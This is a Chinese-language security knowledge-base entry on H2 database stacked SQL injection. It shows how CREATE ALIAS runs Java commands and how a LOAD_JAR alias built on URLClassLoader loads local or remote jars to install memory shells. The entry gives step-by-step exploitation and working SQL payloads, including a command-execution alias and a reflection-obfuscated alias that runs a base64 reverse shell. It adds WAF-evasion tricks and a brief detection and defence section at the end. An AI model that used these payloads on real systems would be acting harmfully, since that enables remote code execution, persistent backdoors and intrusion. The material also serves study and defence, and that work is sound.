---
id: web-java-component-h2-sqli-create-alias-load-jar-memshell
title: H2 堆叠 SQL 注入：CREATE ALIAS 内嵌源码直接执行命令，或定义 LOAD_JAR 别名用 URLClassLoader 加载本地/远程 jar 与 class 投放内存马
type: scenario
domain: web
path: web/java/component
technique: h2-sqli-create-alias-load-jar
tags:
- java
- h2
- sqli
- stacked-query
- create-alias
- classloader
- urlclassloader
- memshell
- waf-bypass
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1046
  verified_at: '2026-12-10T16:39:03+08:00'
  notes: 已对照原文N1Junior EasyDB节核对：堆叠注入CREATE ALIAS内嵌源码、LOAD_JAR别名URLClassLoader加载本地远程jar与class目录、反射字符串拼接与base64反弹shell均与原文payload一致；原文未标注H2版本故未设affected_versions；未复跑
url: /docs/web/java/component/web-java-component-h2-sqli-create-alias-load-jar-memshell/
draft: false
kb_aliases:
- H2 注入 CREATE ALIAS 执行命令
- LOAD_JAR 别名加载 jar
- H2 SQL 注入加载恶意 class
- CREATE ALIAS $$ 源码 $$
- 反射字符串拼接绕 H2 注入过滤
---

## 一句话结论

当应用把用户输入拼接进 H2 查询（如登录处 `String.format` 拼 SQL）且数据库允许堆叠语句时，注入点可直接用 `CREATE ALIAS` 定义 Java 函数执行命令（`AS $$ 源码 $$` 或 `AS '源码'`，再 `CALL`）；更灵活的姿势是在别名方法体内用 `URLClassLoader` 从本地路径或 `http://` 远程加载攻击者 jar（或 class 目录）并反射调用其方法——即 `LOAD_JAR` 别名，用于不出网/出网环境下投放内存马或分阶段载荷；对关键字过滤可用反射字符串拼接（`"R"+"untime"`）与 jar 改名规避。

## 原理

- **H2 的 CREATE ALIAS**：H2 支持在 SQL 中 `CREATE ALIAS name AS $$ Java 源码 $$`（或单引号包源码），由数据库调用运行期 javac 把源码编译成类并注册为函数；`CALL name(args)` 即执行该 Java 方法。它本质上是数据库内建的「定义并执行代码」功能，SQL 注入一旦能堆叠到 `CREATE ALIAS`，就从数据读取升级为代码执行。
- **堆叠语句**：H2 允许一次执行多条以分号分隔的语句（原文注入形如 `admin' or 1=1;CREATE ALIAS ...;CALL ...;--+`），登录逻辑的布尔注入前缀只用于让语句正常进入执行路径，真正动作在后续堆叠语句。
- **直接执行命令**：最小别名用 `void exec(String cmd){ Runtime.getRuntime().exec(cmd); }` 或带返回值的 `SHELLEXEC`（用 `Scanner` 读进程输出并 return），`CALL` 时把命令当参数传入；有回显需求时用返回值的别名。
- **LOAD_JAR 别名（类加载原语）**：别名方法体接收 `jarPath/className/methodName`，用 `new URL("file:"+jarPath)`（本地）或 `new URL(jarPath)`（远程 http）构造 `URLClassLoader`，`loadClass` 后 `getDeclaredConstructor().newInstance()` 并反射调用指定方法。这样 SQL 注入只需传入路径与类/方法名，实际载荷（内存马、回显类）放在 jar/class 里，便于分阶段与复用。
- **jar/class 形态**：本地 jar、远程 http jar、解包后的 class 目录都可加载（class 目录方式需把内部类如 `EvilFilter$1.class` 一并放入）；远程 jar 的文件名不能含敏感字，打好的 jar 改名后再投放即可绕过基于文件名的过滤。
- **免杀变体**：用反射字符串拼接构造类名与方法名——`String R="R"+"untime"; Class.forName("java.lang."+R); c.getMethod("get"+R).invoke(null); c.getMethod("exe"+"c", String.class).invoke(rt, cmd)`——使 `Runtime`/`exec` 等关键字不以明文出现在 SQL 里，绕过只做字符串匹配的 WAF；反弹 shell 用 `bash -c {echo,<base64>}|{base64,-d}|{bash,-i}` 形式减少明文命令特征。
- **为什么成立**：H2 作为内嵌数据库默认带完整 Java 代码执行能力（源码编译、别名、类加载），SQL 注入的信任边界直接被跨越；别名方法体内可以合法使用任意 JDK 类，URLClassLoader 加载的类与业务类同权限运行。

## 触发条件

- 目标使用 H2 数据库，注入点允许堆叠多条语句（登录/查询参数以字符串拼接进入 SQL）。
- 运行环境带 javac（`CREATE ALIAS AS 源码` 可用），或攻击者可通过 `LOAD_JAR` 把已编译 jar/class 放到目标可读路径/可访问的 HTTP 地址（无 javac 时后者仍可用）。
- SQL 侧过滤可绕过（`--+` 注释截断、`$$` 分隔、补集/反射拼接、jar 改名等）。
- 目标进程可执行子进程或可从攻击者地址拉取 jar。

## 利用步骤

1. 确认注入与堆叠执行：先用 `admin' or 1=1;SELECT ...;--+` 一类语句验证多语句生效、注释符合目标语法。
2. 最小验证代码执行：`CREATE ALIAS SHELLEXEC AS $$ ...Scanner 读 exec 输出... $$; CALL SHELLEXEC('whoami')`，通过查询返回/报错确认可回显。
3. 若目标无 javac 或需要复用载荷：本地编译恶意类（内存马/回显类），打成 jar；远程投放时给 jar 改一个不含敏感词的名字，放到 HTTP 服务；本地投放则放到目标可读路径。
4. 注入 `CREATE ALIAS IF NOT EXISTS LOAD_JAR AS '...URLClassLoader...'`，再 `CALL LOAD_JAR('<jar 路径或 URL>', '<类名>', '<方法名>')` 完成类加载与方法调用。
5. 无 javac 且只能本地 class 时，把 class 及相关内部类放到目录，用 `file:` URL 加载 class 目录。
6. 无回显时改用反射别名执行 base64 反弹 shell，或在别名内把结果写入可访问位置。

## PoC

最小命令执行与 LOAD_JAR（按原文 payload 精简）：

```sql
-- 直接执行（有回显）
CREATE ALIAS SHELLEXEC AS $$ String shellexec(String cmd) throws java.io.IOException {
  java.util.Scanner s = new java.util.Scanner(Runtime.getRuntime().exec(cmd).getInputStream()).useDelimiter("\\A");
  return s.hasNext() ? s.next() : "";
}$$;
CALL SHELLEXEC('calc');

-- 定义类加载别名
CREATE ALIAS IF NOT EXISTS LOAD_JAR AS 'void loadJar(String jarPath, String className, String methodName) throws Exception {
  java.net.URL jarUrl = new java.net.URL("file:" + jarPath);
  java.net.URLClassLoader cl = new java.net.URLClassLoader(new java.net.URL[]{jarUrl});
  Class<?> c = cl.loadClass(className);
  Object o = c.getDeclaredConstructor().newInstance();
  java.lang.reflect.Method m = c.getMethod(methodName);
  m.invoke(o);
}';
CALL LOAD_JAR('D:\\path\\springShell.jar', 'InjectToController2', 'hacked');

-- 远程 jar：new java.net.URL(jarPath) 接收 http:// 地址（jar 先改名）
```

```sql
-- 反射字符串拼接 + base64 反弹 shell
CREATE ALIAS evil AS $$ void jerry(String cmd) throws Exception {
  String R = "R" + "untime";
  Class<?> c = Class.forName("java.lang." + R);
  Object rt = c.getMethod("get" + R).invoke(null);
  c.getMethod("exe" + "c", String.class).invoke(rt, cmd);
}$$;
CALL evil('bash -c {echo,<base64>}|{base64,-d}|{bash,-i}');
```

原文给出多组可用 payload 并在题目环境打通；未在本机复跑。

## 变体与关联

- H2 其它入口的 CREATE ALIAS/受限环境姿势：INIT 单语句、RUNSCRIPT、JS 触发器、`CREATE ALIAS ... FOR` 静态方法、写 .so + System.load 见 [[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]、[[web-java-component-h2-jre-only-create-alias-static-method-rce]]、[[web-java-component-h2-create-alias-file-write-system-load]]；JDBC URL INIT 版本见 [[web-java-deserialization-h2-jdbc-init-create-alias-rce]]。
- 同类 SQLi→H2 CREATE ALIAS 链（另一入口与括号截断技巧）：[[ctf-web-ktor-websocket-dsl-sqli-h2-create-alias]]。
- 加载 jar/class 之后的执行面：内存马注册（如 [[web-java-framework-solon-filter-memshell-chainmanager-reflect]]、[[web-java-framework-micronaut-filter-memshell-alwaysmatcheshttpfilters]]）或回显类；远程 jar 加载的通用变体见 [[web-java-classloader-deser-addurl-remote-jar-jdbc-spi-driver-backdoor]]。
- 边界：H2 2.x 对 `CREATE ALIAS` 源码编译的限制、目标 JRE 无 javac、注入点只允许单语句、SQL 白名单/参数化、WAF 拦 `CREATE ALIAS`/`URLClassLoader`、目标无法读取 jar 路径或出网拉取时，相应分支失效；原文未标注 H2 版本。

## 检测与防御

- 检测：SQL 日志/请求中出现 `CREATE ALIAS`、`CALL`、`$$`/单引号包裹的 Java 源码、`URLClassLoader`、`Runtime`、`base64 -d`；H2 审计日志出现别名创建；应用进程加载非业务路径的 jar/class、创建子进程或反弹连接。
- 防御：SQL 全部参数化，禁止拼接；H2 生产环境移除或禁用 `CREATE ALIAS`、`RUNSCRIPT` 等危险特性并限制数据库账号权限；运行在无 javac 的 JRE 并收紧类加载；对注入点做类型/语法校验；WAF 仅作补充，不依赖关键字黑名单。
